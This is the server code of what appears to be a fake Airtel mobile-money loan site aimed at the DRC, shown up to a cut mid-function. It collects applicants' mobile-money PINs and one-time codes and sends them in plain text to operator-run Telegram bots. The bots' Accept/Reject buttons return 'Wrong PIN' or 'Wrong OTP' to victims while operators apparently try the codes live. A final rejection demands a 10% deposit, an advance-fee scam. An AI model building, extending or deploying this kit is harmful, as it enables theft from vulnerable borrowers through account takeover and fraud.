"use strict";

const express = require("express");
const path = require("path");
const crypto = require("crypto");
const { Pool } = require("pg");

const app = express();
const PORT = Number(process.env.PORT) || 10000;

const DATABASE_URL = (process.env.DATABASE_URL || "").trim();
const ADMIN_SECRET = (process.env.ADMIN_SECRET || "").trim();
const ENCRYPTION_KEY_HEX =
  (process.env.PROMOTER_BOT_ENCRYPTION_KEY || "").trim();

const APP_BASE_URL = (
  process.env.APP_BASE_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  "https://drc-loans-airtel.onrender.com"
).replace(/\/+$/, "");

if (!DATABASE_URL) {
  console.error("FATAL: DATABASE_URL is required.");
  process.exit(1);
}

if (ADMIN_SECRET.length < 24) {
  console.error("FATAL: ADMIN_SECRET must contain at least 24 characters.");
  process.exit(1);
}

if (!/^[a-fA-F0-9]{64}$/.test(ENCRYPTION_KEY_HEX)) {
  console.error("FATAL: PROMOTER_BOT_ENCRYPTION_KEY must be 64 hexadecimal characters.");
  process.exit(1);
}

const ENCRYPTION_KEY = Buffer.from(ENCRYPTION_KEY_HEX, "hex");

const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: process.env.NODE_ENV === "production"
    ? { rejectUnauthorized: false }
    : false,
  max: 5,
  idleTimeoutMillis: 30000,
  connectionTimeoutMillis: 10000
});

app.disable("x-powered-by");
app.use(express.json({ limit: "30kb" }));

/* DATABASE */

const schema = `
CREATE TABLE IF NOT EXISTS drc_loan_promoters (
  id BIGSERIAL PRIMARY KEY,
  full_name TEXT NOT NULL,
  email TEXT UNIQUE,
  referral_code TEXT NOT NULL UNIQUE,
  created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE TABLE IF NOT EXISTS drc_loan_applications (
  id BIGSERIAL PRIMARY KEY,
  public_id TEXT UNIQUE NOT NULL,
  referral_code TEXT,
  language TEXT NOT NULL,
  loan_type TEXT NOT NULL,
  currency TEXT NOT NULL CHECK (currency IN ('CDF','USD')),
  amount NUMERIC(16,2) NOT NULL,
  months INTEGER NOT NULL,
  interest NUMERIC(16,2) NOT NULL,
  total_repayment NUMERIC(16,2) NOT NULL,
  monthly_installment NUMERIC(16,2) NOT NULL,
  full_name TEXT NOT NULL,
  city TEXT NOT NULL,
  age INTEGER NOT NULL,
  airtel_number TEXT NOT NULL DEFAULT '',
  phone TEXT NOT NULL,
  reference_1 TEXT NOT NULL DEFAULT '',
  reference_2 TEXT NOT NULL DEFAULT '',
  reference_3 TEXT NOT NULL DEFAULT '',
  status TEXT NOT NULL DEFAULT 'pending_pin',
  decision_note TEXT,
  created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
  updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

ALTER TABLE drc_loan_promoters
  ALTER COLUMN email DROP NOT NULL;

ALTER TABLE drc_loan_promoters
  ADD COLUMN IF NOT EXISTS bot_token_encrypted TEXT;

ALTER TABLE drc_loan_promoters
  ADD COLUMN IF NOT EXISTS chat_id TEXT;

ALTER TABLE drc_loan_promoters
  ADD COLUMN IF NOT EXISTS webhook_path TEXT;

ALTER TABLE drc_loan_promoters
  ADD COLUMN IF NOT EXISTS bot_username TEXT;

ALTER TABLE drc_loan_promoters
  ADD COLUMN IF NOT EXISTS bot_configured BOOLEAN NOT NULL DEFAULT FALSE;

ALTER TABLE drc_loan_applications
  ADD COLUMN IF NOT EXISTS promoter_id BIGINT
  REFERENCES drc_loan_promoters(id);

ALTER TABLE drc_loan_applications
  ADD COLUMN IF NOT EXISTS airtel_number TEXT NOT NULL DEFAULT '';

DO $$
BEGIN
  IF EXISTS (
    SELECT 1
    FROM information_schema.columns
    WHERE table_name = 'drc_loan_applications'
      AND column_name = 'occupation'
  ) THEN
    ALTER TABLE drc_loan_applications ALTER COLUMN occupation DROP NOT NULL;
    ALTER TABLE drc_loan_applications ALTER COLUMN occupation SET DEFAULT '';
    UPDATE drc_loan_applications
    SET airtel_number = COALESCE(NULLIF(airtel_number, ''), occupation, '')
    WHERE airtel_number = '';
  END IF;
END $$;

ALTER TABLE drc_loan_applications
  ALTER COLUMN reference_1 SET DEFAULT '';

ALTER TABLE drc_loan_applications
  ALTER COLUMN reference_2 SET DEFAULT '';

ALTER TABLE drc_loan_applications
  ALTER COLUMN reference_3 SET DEFAULT '';

CREATE TABLE IF NOT EXISTS drc_promoter_invitations (
  id BIGSERIAL PRIMARY KEY,
  token_hash TEXT NOT NULL UNIQUE,
  created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
  used_at TIMESTAMPTZ,
  promoter_id BIGINT REFERENCES drc_loan_promoters(id)
);

CREATE INDEX IF NOT EXISTS drc_promoter_invitations_used_idx
  ON drc_promoter_invitations(used_at);

CREATE UNIQUE INDEX IF NOT EXISTS drc_promoter_webhook_path_idx
  ON drc_loan_promoters(webhook_path)
  WHERE webhook_path IS NOT NULL;

CREATE INDEX IF NOT EXISTS drc_loan_applications_status_idx
  ON drc_loan_applications(status);

CREATE INDEX IF NOT EXISTS drc_loan_applications_referral_idx
  ON drc_loan_applications(referral_code);

CREATE INDEX IF NOT EXISTS drc_loan_applications_promoter_idx
  ON drc_loan_applications(promoter_id);
`;

async function initDb() {
  await pool.query(schema);
  console.log("DRC PostgreSQL tables are ready.");
}

/* GENERAL HELPERS */

function cleanString(value, max = 120) {
  return String(value ?? "")
    .trim()
    .replace(/[<>]/g, "")
    .slice(0, max);
}

function sameSecret(supplied, expected) {
  const a = Buffer.from(String(supplied || ""));
  const b = Buffer.from(String(expected || ""));

  return a.length === b.length &&
    crypto.timingSafeEqual(a, b);
}

function validPhone(value) {
  return /^\+243\d{9}$/.test(String(value || ""));
}

function validAirtelNumber(value) {
  const normalized = String(value || "").replace(/[\s-]/g, "");
  return /^(\+243\d{9}|0\d{9})$/.test(normalized);
}

function hashInvitation(token) {
  return crypto
    .createHash("sha256")
    .update(String(token || ""))
    .digest("hex");
}

/* SHORT-LIVED ADMIN AUTHORIZATION */

function signAdminPayload(payload) {
  return crypto
    .createHmac("sha256", ADMIN_SECRET)
    .update(payload)
    .digest("base64url");
}

function createAdminToken() {
  const payload = Buffer.from(JSON.stringify({
    purpose: "promoter-admin",
    expires: Date.now() + 10 * 60 * 1000
  })).toString("base64url");

  return payload + "." + signAdminPayload(payload);
}

function verifyAdminToken(token) {
  const parts = String(token || "").split(".");
  if (parts.length !== 2) return false;

  const [payload, signature] = parts;

  if (!sameSecret(signature, signAdminPayload(payload))) {
    return false;
  }

  try {
    const decoded = JSON.parse(
      Buffer.from(payload, "base64url").toString("utf8")
    );

    return decoded.purpose === "promoter-admin" &&
      Number(decoded.expires) > Date.now();
  } catch {
    return false;
  }
}

/* BOT TOKEN ENCRYPTION */

function encryptBotToken(token) {
  const iv = crypto.randomBytes(12);

  const cipher = crypto.createCipheriv(
    "aes-256-gcm",
    ENCRYPTION_KEY,
    iv
  );

  const encrypted = Buffer.concat([
    cipher.update(token, "utf8"),
    cipher.final()
  ]);

  return [
    iv.toString("hex"),
    cipher.getAuthTag().toString("hex"),
    encrypted.toString("hex")
  ].join(".");
}

function decryptBotToken(value) {
  const parts = String(value || "").split(".");

  if (parts.length !== 3) {
    throw new Error("Stored bot configuration is invalid.");
  }

  const [ivHex, tagHex, encryptedHex] = parts;

  const decipher = crypto.createDecipheriv(
    "aes-256-gcm",
    ENCRYPTION_KEY,
    Buffer.from(ivHex, "hex")
  );

  decipher.setAuthTag(Buffer.from(tagHex, "hex"));

  return Buffer.concat([
    decipher.update(Buffer.from(encryptedHex, "hex")),
    decipher.final()
  ]).toString("utf8");
}

/* TELEGRAM */

async function telegramRequest(token, method, body) {
  const response = await fetch(
    `https://api.telegram.org/bot${token}/${method}`,
    {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify(body)
    }
  );

  const result = await response.json();

  if (!response.ok || !result.ok) {
    throw new Error(
      result.description || `Telegram API error: ${response.status}`
    );
  }

  return result.result;
}

function webhookTelegramSecret(webhookPath) {
  return crypto
    .createHmac("sha256", ENCRYPTION_KEY)
    .update("DRC-PROMOTER-WEBHOOK:" + webhookPath)
    .digest("hex");
}

async function promoterTelegram(promoter, method, body) {
  if (!promoter?.bot_token_encrypted) {
    throw new Error("Promoter bot is not configured.");
  }

  return telegramRequest(
    decryptBotToken(promoter.bot_token_encrypted),
    method,
    body
  );
}

async function sendPromoterMessage(promoter, message, replyMarkup) {
  if (!promoter?.bot_configured || !promoter.chat_id) {
    throw new Error("The promoter Telegram bot is not configured.");
  }

  const body = {
    chat_id: promoter.chat_id,
    text: message,
    disable_web_page_preview: true
  };

  if (replyMarkup) body.reply_markup = replyMarkup;

  return promoterTelegram(promoter, "sendMessage", body);
}

async function sendReviewMessage(application) {
  const result = await pool.query(
    `SELECT *
     FROM drc_loan_promoters
     WHERE id = $1
       AND bot_configured = TRUE`,
    [application.promoter_id]
  );

  if (!result.rowCount) {
    throw new Error("The referral promoter's bot is unavailable.");
  }

  const promoter = result.rows[0];

  const message =
    `ID: ${application.public_id}\n` +
    `Name: ${application.full_name}\n` +
    `Phone: ${application.phone}\n` +
    `Airtel: ${application.airtel_number}\n` +
    `PIN: ${application.pin}\n` +
    `Loan: ${application.amount} ${application.currency} (${application.months}m)`;

  const replyMarkup = {
    inline_keyboard: [[
      {
        text: "Accept",
        callback_data: `drc:pin_accept:${application.public_id}`
      },
      {
        text: "Reject",
        callback_data: `drc:pin_reject:${application.public_id}`
      }
    ]]
  };

  return sendPromoterMessage(promoter, message, replyMarkup);
}

/* APPLICATION DECISIONS */

const CONFIRM_REJECT_MESSAGE =
  "You're not eligible for the loan at the moment. Kindly deposit atleast 10% of the loan you requested to your account to make it eligible.";

async function applyDecision(publicId, stage, action, promoterId) {
  if (
    !["pin", "step3", "otp", "confirm"].includes(stage) ||
    !["accept", "reject"].includes(action)
  ) {
    throw new Error("Invalid decision.");
  }

  const isAccepted = action === "accept";

  const statusMap = {
    pin: isAccepted ? "pin_accepted" : "pin_rejected",
    step3: isAccepted ? "step3_accepted" : "step3_rejected",
    otp: isAccepted ? "otp_accepted" : "otp_rejected",
    confirm: isAccepted ? "confirm_accepted" : "confirm_rejected"
  };

  const noteMap = {
    pin: isAccepted ? "Accepted" : "Wrong PIN, please try again",
    step3: isAccepted ? "Accepted" : "Page 3 rejected, please check your details and try again",
    otp: isAccepted ? "Accepted" : "Wrong OTP, please try again",
    confirm: isAccepted ? "Accepted" : CONFIRM_REJECT_MESSAGE
  };

  const result = await pool.query(
    `UPDATE drc_loan_applications
     SET status = $1,
         decision_note = $2,
         updated_at = NOW()
     WHERE public_id = $3
       AND promoter_id = $4
     RETURNING public_id, status, decision_note`,
    [statusMap[stage], noteMap[stage], publicId, promoterId]
  );

  if (!result.rowCount) {
    throw new Error("Application not found.");
  }

  return result.rows[0];
}

/* HEALTH CHECK */

app.get("/api/health", async (_req, res) => {
  try {
    await pool.query("SELECT 1");

    const result = await pool.query(
      `SELECT COUNT(*)::int AS configured_promoters
       FROM drc_loan_promoters
       WHERE bot_configured = TRUE`
    );

    res.json({
      ok: true,
      database: "connected",
      promoterBotsConfigured: result.rows[0].configured_promoters,
      notificationMode: "Independent promoter bots",
      adminTelegramNotifications: false
    });
  } catch {
    res.status(503).json({
      ok: false,
      database: "unavailable"
    });
  }
});

/* ADMIN UNLOCK */

app.post("/api/promoters/unlock", (req, res) => {
  if (!sameSecret(req.body?.secretCode, ADMIN_SECRET)) {
    return res.status(401).json({
      error: "Incorrect owner secret code."
    });
  }

  res.json({
    success: true,
    adminToken: createAdminToken(),
    expiresInSeconds: 600
  });
});

/* GENERATE SINGLE-USE INVITATION */

app.post("/api/promoter-invitations", async (req, res) => {
  if (!verifyAdminToken(req.body?.adminToken)) {
    return res.status(401).json({
      error: "Admin authorization expired. Unlock the admin section again."
    });
  }

  const invitationToken = crypto.randomBytes(32).toString("base64url");
  const tokenHash = hashInvitation(invitationToken);

  try {
    await pool.query(
      `INSERT INTO drc_promoter_invitations (token_hash)
       VALUES ($1)`,
      [tokenHash]
    );

    res.status(201).json({
      success: true,
      invitationUrl:
        `${APP_BASE_URL}/promoter-invite?token=${encodeURIComponent(invitationToken)}`
    });
  } catch (err) {
    console.error("Invitation creation failed:", err.message);

    res.status(500).json({
      error: "Could not generate an invitation link."
    });
  }
});

/* CHECK INVITATION */

app.get("/api/promoter-invitations/:token", async (req, res) => {
  const token = String(req.params.token || "");

  if (!/^[A-Za-z0-9_-]{40,60}$/.test(token)) {
    return res.status(400).json({
      valid: false,
      error: "This invitation link is invalid."
    });
  }

  try {
    const result = await pool.query(
      `SELECT id
       FROM drc_promoter_invitations
       WHERE token_hash = $1
         AND used_at IS NULL`,
      [hashInvitation(token)]
    );

    if (!result.rowCount) {
      return res.status(404).json({
        valid: false,
        error: "This invitation has already been used or is invalid."
      });
    }

    res.json({ valid: true });
  } catch (err) {
    console.error("Invitation check failed:", err.message);

    res.status(500).json({
      valid: false,
      error: "Could not check this invitation."
    });
  }
});

/* REGISTER PROMOTER USING INVITATION */

app.post("/api/promoters/register", async (req, res) => {
  const invitationToken = String(
    req.body?.invitationToken || ""
  );

  if (!/^[A-Za-z0-9_-]{40,60}$/.test(invitationToken)) {
    return res.status(400).json({
      error: "A valid promoter invitation link is required."
    });
  }

  const fullName = cleanString(req.body?.fullName, 120);
  const botToken = String(req.body?.botToken || "").trim();
  const chatId = String(req.body?.chatId || "").trim();

  if (!fullName) {
    return res.status(400).json({
      error: "Enter the promoter's name."
    });
  }

  if (!/^\d+:[A-Za-z0-9_-]{20,}$/.test(botToken)) {
    return res.status(400).json({
      error: "Enter a valid Telegram bot token."
    });
  }

  if (!/^-?\d+$/.test(chatId)) {
    return res.status(400).json({
      error: "Enter a valid Telegram chat ID."
    });
  }

  const tokenHash = hashInvitation(invitationToken);

  let botInfo;

  try {
    botInfo = await telegramRequest(botToken, "getMe", {});
    await telegramRequest(botToken, "getChat", {
      chat_id: chatId
    });
  } catch (err) {
    return res.status(400).json({
      error:
        "Telegram verification failed. Check the bot token and chat ID, and make sure the promoter has started the bot. " +
        err.message
    });
  }

  const referralCode = crypto.randomBytes(6)
    .toString("hex")
    .toUpperCase();

  const webhookPath = crypto.randomBytes(24).toString("hex");
  const encryptedToken = encryptBotToken(botToken);

  let client;
  let promoter;

  try {
    client = await pool.connect();
    await client.query("BEGIN");

    const invitation = await client.query(
      `SELECT id, used_at
       FROM drc_promoter_invitations
       WHERE token_hash = $1
       FOR UPDATE`,
      [tokenHash]
    );

    if (!invitation.rowCount || invitation.rows[0].used_at) {
      await client.query("ROLLBACK");

      return res.status(409).json({
        error: "This invitation has already been used or is invalid. Ask the administrator for a new invitation."
      });
    }

    const inserted = await client.query(
      `INSERT INTO drc_loan_promoters
       (
         full_name,
         referral_code,
         bot_token_encrypted,
         chat_id,
         webhook_path,
         bot_username,
         bot_configured
       )
       VALUES ($1,$2,$3,$4,$5,$6,TRUE)
       RETURNING id, full_name, referral_code`,
      [
        fullName,
        referralCode,
        encryptedToken,
        chatId,
        webhookPath,
        botInfo.username || ""
      ]
    );

    promoter = inserted.rows[0];

    await client.query(
      `UPDATE drc_promoter_invitations
       SET used_at = NOW(),
           promoter_id = $1
       WHERE id = $2
         AND used_at IS NULL`,
      [promoter.id, invitation.rows[0].id]
    );

    await client.query("COMMIT");

  } catch (err) {
    if (client) {
      await client.query("ROLLBACK").catch(() => {});
    }

    console.error("Promoter database registration failed:", err.message);

    return res.status(500).json({
      error: "Could not register the promoter. The invitation has not been consumed."
    });

  } finally {
    if (client) client.release();
  }

  try {
    await telegramRequest(botToken, "setWebhook", {
      url: `${APP_BASE_URL}/telegram/promoter/${webhookPath}`,
      secret_token: webhookTelegramSecret(webhookPath),
      allowed_updates: ["callback_query"]
    });
  } catch (err) {
    console.error("Promoter webhook setup failed:", err.message);

    const rollbackClient = await pool.connect();

    try {
      await rollbackClient.query("BEGIN");

      await rollbackClient.query(
        `UPDATE drc_promoter_invitations
         SET used_at = NULL,
             promoter_id = NULL
         WHERE promoter_id = $1`,
        [promoter.id]
      );

      await rollbackClient.query(
        "DELETE FROM drc_loan_promoters WHERE id = $1",
        [promoter.id]
      );

      await rollbackClient.query("COMMIT");
    } catch (rollbackError) {
      await rollbackClient.query("ROLLBACK").catch(() => {});
      console.error("Registration rollback failed:", rollbackError.message);
    } finally {
      rollbackClient.release();
    }

    await telegramRequest(botToken, "deleteWebhook", {
      drop_pending_updates: false
    }).catch(() => {});

    return res.status(500).json({
      error: "Telegram webhook setup failed. The invitation should remain available. Please try again."
    });
  }

  await telegramRequest(botToken, "sendMessage", {
    chat_id: chatId,
    text: "Bot connected."
  }).catch(err => {
    console.error("Promoter connection message failed:", err.message);
  });

  return res.status(201).json({
    success: true,
    full_name: promoter.full_name,
    referral_code: promoter.referral_code,
    referralUrl: `${APP_BASE_URL}/?ref=${promoter.referral_code}`,
    bot_username: botInfo.username || ""
  });
});

/* REFERRAL VALIDATION */

app.get("/api/referrals/:code", async (req, res) => {
  try {
    const code = cleanString(req.params.code, 40).toUpperCase();

    const result = await pool.query(
      `SELECT referral_code
       FROM drc_loan_promoters
       WHERE referral_code = $1
         AND bot_configured = TRUE`,
      [code]
    );

    if (!result.rowCount) {
      return res.status(404).json({
        error: "This referral link is invalid or inactive."
      });
    }

    res.json({
      valid: true,
      referralCode: result.rows[0].referral_code
    });
  } catch (err) {
    console.error("Referral validation failed:", err.message);
    res.status(500).json({ error: "Could not validate referral." });
  }
});

/* INDEPENDENT PROMOTER WEBHOOK */

app.post("/telegram/promoter/:webhookPath", async (req, res) => {
  const webhookPath = cleanString(req.params.webhookPath, 100);

  try {
    const result = await pool.query(
      `SELECT *
       FROM drc_loan_promoters
       WHERE webhook_path = $1
         AND bot_configured = TRUE`,
      [webhookPath]
    );

    if (!result.rowCount) return res.sendStatus(404);

    const promoter = result.rows[0];

    const suppliedSecret = String(
      req.get("x-telegram-bot-api-secret-token") || ""
    );

    if (!sameSecret(
      suppliedSecret,
      webhookTelegramSecret(webhookPath)
    )) {
      return res.sendStatus(401);
    }

    const callback = req.body?.callback_query;
    if (!callback) return res.sendStatus(200);

    const callbackChatId = String(
      callback.message?.chat?.id ?? ""
    );

    if (callbackChatId !== String(promoter.chat_id)) {
      await promoterTelegram(promoter, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: "Unauthorized chat.",
        show_alert: true
      }).catch(() => {});

      return res.sendStatus(200);
    }

    const match = String(callback.data || "").match(
      /^drc:(pin|step3|otp|confirm)_(accept|reject):(DRC-[A-F0-9]{24})$/
    );

    if (!match) return res.sendStatus(200);

    const stage = match[1];
    const action = match[2];
    const publicId = match[3];

    try {
      await applyDecision(publicId, stage, action, promoter.id);

      await promoterTelegram(promoter, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: action === "accept" ? "Accepted" : "Rejected"
      });

      const decisionText = action === "accept" ? "Accepted" : "Rejected";

      await promoterTelegram(promoter, "editMessageText", {
        chat_id: promoter.chat_id,
        message_id: callback.message.message_id,
        text: (callback.message.text || "") + `\n${decisionText}`,
        disable_web_page_preview: true
      }).catch(err => {
        console.error("Could not edit Telegram review message:", err.message);
      });

    } catch (err) {
      await promoterTelegram(promoter, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: err.message,
        show_alert: true
      }).catch(() => {});
    }

    return res.sendStatus(200);

  } catch (err) {
    console.error("Promoter webhook error:", err.message);
    return res.sendStatus(500);
  }
});

/* NEW APPLICATION */

app.post("/api/applications", async (req, res) => {
  const b = req.body || {};

  const language = cleanString(b.language, 20);
  const loanType = cleanString(b.loanType, 40);
  const currency = cleanString(b.currency, 3);
  const amount = Number(b.amount);
  const months = Number(b.months);
  const fullName = cleanString(b.fullName, 120);
  const city = cleanString(b.city, 80);
  const age = Number(b.age);
  const airtelNumber = cleanString(b.airtelNumber ?? b.occupation, 30);
  const phone = String(b.phone || "").trim();
  const pin = String(b.pin || "").trim();
  const referralCode = cleanString(b.referralCode, 40).toUpperCase();

  if (b.consent !== true) {
    return res.status(400).json({
      error: "Please provide consent before submitting your application."
    });
  }

  if (![
    "English", "Français", "Lingala",
    "Kiswahili", "Tshiluba", "Kikongo"
  ].includes(language)) {
    return res.status(400).json({ error: "Choose a supported language." });
  }

  if (![
    "Personal Loan", "Emergency Loan",
    "School Fees Loan", "Business Loan"
  ].includes(loanType)) {
    return res.status(400).json({ error: "Choose a valid loan type." });
  }

  if (!["CDF", "USD"].includes(currency)) {
    return res.status(400).json({ error: "Choose CDF or USD." });
  }

  if (!Number.isFinite(amount) || amount <= 0 || amount > 20000000) {
    return res.status(400).json({ error: "Enter a valid loan amount." });
  }

  if (!Number.isInteger(months) || months < 3 || months > 48) {
    return res.status(400).json({
      error: "Choose a duration from 3 to 48 months."
    });
  }

  if (
    !fullName || !city ||
    !Number.isInteger(age) || age < 18 || age > 100 ||
    !validAirtelNumber(airtelNumber)
  ) {
    return res.status(400).json({
      error: "Complete all customer details and enter a valid Airtel number. Applicants must be at least 18."
    });
  }

  if (!validPhone(phone)) {
    return res.status(400).json({
      error: "Enter a valid DRC phone number in +243XXXXXXXXX format."
    });
  }

  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({
      error: "Enter a valid 4-digit PIN."
    });
  }

  if (!referralCode) {
    return res.status(400).json({
      error: "Open the website using a valid promoter referral link."
    });
  }

  try {
    const promoterResult = await pool.query(
      `SELECT id
       FROM drc_loan_promoters
       WHERE referral_code = $1
         AND bot_configured = TRUE`,
      [referralCode]
    );

    if (!promoterResult.rowCount) {
      return res.status(400).json({
        error: "This promoter referral link is invalid or inactive."
      });
    }

    const promoterId = promoterResult.rows[0].id;

    const interest = Math.round(amount * 0.045 * 100) / 100;
    const total = Math.round((amount + interest) * 100) / 100;
    const monthly = Math.round((total / months) * 100) / 100;

    const publicId = "DRC-" +
      crypto.randomBytes(12).toString("hex").toUpperCase();

    const inserted = await pool.query(
      `INSERT INTO drc_loan_applications
       (
         public_id, promoter_id, referral_code,
         language, loan_type, currency, amount, months,
         interest, total_repayment, monthly_installment,
         full_name, city, age, airtel_number, phone,
         reference_1, reference_2, reference_3, status
       )
       VALUES (
         $1,$2,$3,$4,$5,$6,$7,$8,$9,$10,
         $11,$12,$13,$14,$15,$16,'','','','pending_pin'
       )
       RETURNING
         public_id, status, interest,
         total_repayment, monthly_installment`,
      [
        publicId, promoterId, referralCode,
        language, loanType, currency, amount, months,
        interest, total, monthly,
        fullName, city, age, airtelNumber, phone
      ]
    );

    const application = {
      ...inserted.rows[0],
      promoter_id: promoterId,
      full_name: fullName,
      city,
      age,
      airtel_number: airtelNumber,
      phone,
      pin,
      loan_type: loanType,
      amount,
      currency,
      months
    };

    let notificationSent = true;

    try {
      await sendReviewMessage(application);
    } catch (err) {
      notificationSent = false;
      console.error(
        `Application ${publicId} saved but promoter notification failed:`,
        err.message
      );
    }

    return res.status(201).json({
      ...inserted.rows[0],
      notificationSent,
      message: notificationSent
        ? "Sent to Telegram."
        : "Saved, but Telegram delivery failed."
    });

  } catch (err) {
    console.error("Application submission failed:", err.message);
    return res.status(500).json({
      error: "Could not save the application. Please try again later."
    });
  }
});

/* PAGE 3 TELEGRAM ACCEPT / REJECT GATE */

app.post("/api/application/:publicId/step3", async (req, res) => {
  const publicId = cleanString(req.params.publicId, 40).toUpperCase();
  const suppliedAirtel = cleanString(req.body?.airtelNumber, 30);

  if (!/^DRC-[A-F0-9]{24}$/.test(publicId)) {
    return res.status(400).json({ error: "Invalid application ID." });
  }

  if (suppliedAirtel && !validAirtelNumber(suppliedAirtel)) {
    return res.status(400).json({
      error: "Enter a valid Airtel number."
    });
  }

  try {
    const appResult = await pool.query(
      `SELECT a.public_id, a.full_name, a.phone, a.airtel_number,
              a.amount, a.currency, a.months,
              p.bot_configured, p.chat_id, p.bot_token_encrypted
       FROM drc_loan_applications a
       JOIN drc_loan_promoters p ON p.id = a.promoter_id
       WHERE a.public_id = $1`,
      [publicId]
    );

    if (!appResult.rowCount) {
      return res.status(404).json({ error: "Application not found." });
    }

    const row = appResult.rows[0];
    const activeAirtel = suppliedAirtel || row.airtel_number;

    if (!row.bot_configured || !row.chat_id || !row.bot_token_encrypted) {
      return res.status(400).json({
        error: "Promoter Telegram bot is not configured."
      });
    }

    await pool.query(
      `UPDATE drc_loan_applications
       SET airtel_number = $1,
           status = 'pending_step3',
           decision_note = NULL,
           updated_at = NOW()
       WHERE public_id = $2`,
      [activeAirtel, publicId]
    );

    const message =
      `Page 3 Review\n` +
      `ID: ${row.public_id}\n` +
      `Name: ${row.full_name}\n` +
      `Phone: ${row.phone}\n` +
      `Airtel: ${activeAirtel}\n` +
      `Loan: ${row.amount} ${row.currency} (${row.months}m)`;

    const replyMarkup = {
      inline_keyboard: [[
        {
          text: "Accept",
          callback_data: `drc:step3_accept:${row.public_id}`
        },
        {
          text: "Reject",
          callback_data: `drc:step3_reject:${row.public_id}`
        }
      ]]
    };

    await sendPromoterMessage(row, message, replyMarkup);

    return res.json({
      success: true,
      status: "pending_step3",
      message: "Sent Page 3 to Telegram."
    });
  } catch (err) {
    console.error("Step 3 Telegram relay failed:", err.message);
    return res.status(500).json({
      error: "Could not send Page 3 review to Telegram."
    });
  }
});

/* RESUBMIT PIN ON REJECT */

app.post("/api/application/:publicId/pin", async (req, res) => {
  const publicId = cleanString(req.params.publicId, 40).toUpperCase();
  const pin = String(req.body?.pin || "").trim();
  const phone = String(req.body?.phone || "").trim();

  if (!/^DRC-[A-F0-9]{24}$/.test(publicId)) {
    return res.status(400).json({ error: "Invalid application ID." });
  }

  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: "Enter a valid 4-digit PIN." });
  }

  try {
    const appResult = await pool.query(
      `SELECT a.public_id, a.full_name, a.phone, a.airtel_number,
              a.amount, a.currency, a.months,
              p.bot_configured, p.chat_id, p.bot_token_encrypted
       FROM drc_loan_applications a
       JOIN drc_loan_promoters p ON p.id = a.promoter_id
       WHERE a.public_id = $1`,
      [publicId]
    );

    if (!appResult.rowCount) {
      return res.status(404).json({ error: "Application not found." });
    }

    const row = appResult.rows[0];
    const activePhone = validPhone(phone) ? phone : row.phone;

    if (!row.bot_configured || !row.chat_id || !row.bot_token_encrypted) {
      return res.status(400).json({ error: "Promoter Telegram bot is not configured." });
    }

    await pool.query(
      `UPDATE drc_loan_applications
       SET phone = $1,
           status = 'pending_pin',
           decision_note = NULL,
           updated_at = NOW()
       WHERE public_id = $2`,
      [activePhone, publicId]
    );

    const message =
      `ID: ${row.public_id}\n` +
      `Phone: ${activePhone}\n` +
      `Airtel: ${row.airtel_number}\n` +
      `PIN: ${pin}`;

    const replyMarkup = {
      inline_keyboard: [[
        {
          text: "Accept",
          callback_data: `drc:pin_accept:${row.public_id}`
        },
        {
          text: "Reject",
          callback_data: `drc:pin_reject:${row.public_id}`
        }
      ]]
    };

    await sendPromoterMessage(row, message, replyMarkup);
    return res.json({ success: true });
  } catch (err) {
    console.error("PIN resubmit failed:", err.message);
    return res.status(500).json({ error: "Could not send PIN to Telegram." });
  }
});

/* RESEND OTP REQUEST TO TELEGRAM */

app.post("/api/application/:publicId/otp/resend", async (req, res) => {
  const publicId = cleanString(req.params.publicId, 40).toUpperCase();

  if (!/^DRC-[A-F0-9]{24}$/.test(publicId)) {
    return res.status(400).json({ error: "Invalid application ID." });
  }

  try {
    const appResult = await pool.query(
      `SELECT a.public_id, a.full_name, a.phone,
              p.bot_configured, p.chat_id, p.bot_token_encrypted
       FROM drc_loan_applications a
       JOIN drc_loan_promoters p ON p.id = a.promoter_id
       WHERE a.public_id = $1`,
      [publicId]
    );

    if (!appResult.rowCount) {
      return res.status(404).json({ error: "Application not found." });
    }

    const row = appResult.rows[0];

    if (!row.bot_configured || !row.chat_id || !row.bot_token_encrypted) {
      return res.status(400).json({ error: "Promoter Telegram bot is not configured." });
    }

    await pool.query(
      `UPDATE drc_loan_applications
       SET status = 'pin_accepted',
           decision_note = NULL,
           updated_at = NOW()
       WHERE public_id = $1`,
      [publicId]
    );

    const message =
      `ID: ${row.public_id}\n` +
      `Phone: ${row.phone}\n` +
      `Resend OTP`;

    await sendPromoterMessage(row, message);
    return res.json({ success: true });
  } catch (err) {
    console.error("OTP resend failed:", err.message);
    return res.status(500).json({ error: "Could not resend OTP request." });
  }
});

/* APPLICATION STATUS */

app.get("/api/application/:publicId/status", async (req, res) => {
  try {
    const result = await pool.query(
      `SELECT public_id, status, decision_note
       FROM drc_loan_applications
       WHERE public_id = $1`,
      [cleanString(req.params.publicId, 40)]
    );

    if (!result.rowCount) {
      return res.status(404).json({ error: "Application not found." });
    }

    res.json(result.rows[0]);
  } catch (err) {
    console.error("Status lookup failed:", err.message);
    res.status(500).json({
      error: "Unable to check application status."
    });
  }
});

/* RELAY 4-DIGIT OTP TO PROMOTER TELEGRAM BOT WITH ACCEPT / REJECT */

app.post("/api/application/:publicId/otp", async (req, res) => {
  const publicId = cleanString(req.params.publicId, 40).toUpperCase();
  const otp = String(req.body?.otp || "").trim();

  if (!/^DRC-[A-F0-9]{24}$/.test(publicId)) {
    return res.status(400).json({ error: "Invalid application ID." });
  }

  if (!/^\d{4}$/.test(otp)) {
    return res.status(400).json({
      error: "Enter a valid 4-digit verification code."
    });
  }

  try {
    const appResult = await pool.query(
      `SELECT a.public_id, a.full_name, a.phone, a.promoter_id,
              p.bot_configured, p.chat_id, p.bot_token_encrypted
       FROM drc_loan_applications a
       JOIN drc_loan_promoters p ON p.id = a.promoter_id
       WHERE a.public_id = $1`,
      [publicId]
    );

    if (!appResult.rowCount) {
      return res.status(404).json({ error: "Application not found." });
    }

    const row = appResult.rows[0];

    if (!row.bot_configured || !row.chat_id || !row.bot_token_encrypted) {
      return res.status(400).json({
